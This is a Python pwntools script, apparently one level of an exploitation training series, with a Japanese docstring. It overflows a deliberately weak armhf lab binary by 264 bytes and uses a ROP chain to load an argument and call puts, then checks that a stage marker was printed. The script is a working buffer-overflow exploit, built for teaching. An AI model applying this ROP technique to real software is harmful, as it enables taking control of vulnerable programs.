"""ROP チェーンで libc の関数を呼ぶ（Lv11）。

aarch64 の Lv11 / x64 の Lv20 と対。題材は `hello_armhf_read`（No PIE / NX / canary 無し）。
Lv10（ret2libc で `system`）との違いは、**引数を自分で組んでから関数を呼ぶ**こと。
ここでは `puts(msg)` を呼んで、チェーンが「値の積み込み → 呼び出し」で動くことを見る。

**実測**: 保存 `lr` までのオフセットは `read` 版の **264**。ガジェットは
`armhf_pop_syscall`（`pop {r0, r1, r2, r7, pc}`）で r0 にメッセージを積み、
`puts@plt`（`0x10380`）へ移す。`write` はこの題材の PLT に無いので `puts` を使う。
"""
from pwn import ELF, p32, flat

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

MARKER = stage_marker(11).encode()
BIN = "hello_armhf_read"


def run() -> bool:
    elf = ELF(binary(BIN), checksec=False)
    s = elf.symbols
    msg = s["armhf_msg_lv11"]
    puts_plt = elf.plt["puts"]
    log.info(f"msg={msg:#x} puts@plt={puts_plt:#x} pop_syscall={s['armhf_pop_syscall']:#x}")

    # pop {r0, r1, r2, r7, pc} → r0 = メッセージ、r1/r2/r7 は捨て、pc = puts@plt
    chain = flat_arch(p32(s["armhf_pop_syscall"]), p32(msg), p32(0), p32(0), p32(0), p32(puts_plt))
    payload = flat_arch(b"A" * OFF_PC_READ, chain)

    for attempt in range(1, 4):
        io = spawn(BIN)
        io.send(payload)
        io.shutdown("send")
        out = io.recvall(timeout=8)
        rc = io.poll()
        io.close()
        if MARKER in out:
            log.success(f"引数を積んでから puts を呼べた（{attempt} 回目）")
            print(MARKER.decode())
            return True
        log.info(f"{attempt} 回目: rc={rc}")
    log.failure("チェーンが通らなかった")
    return False
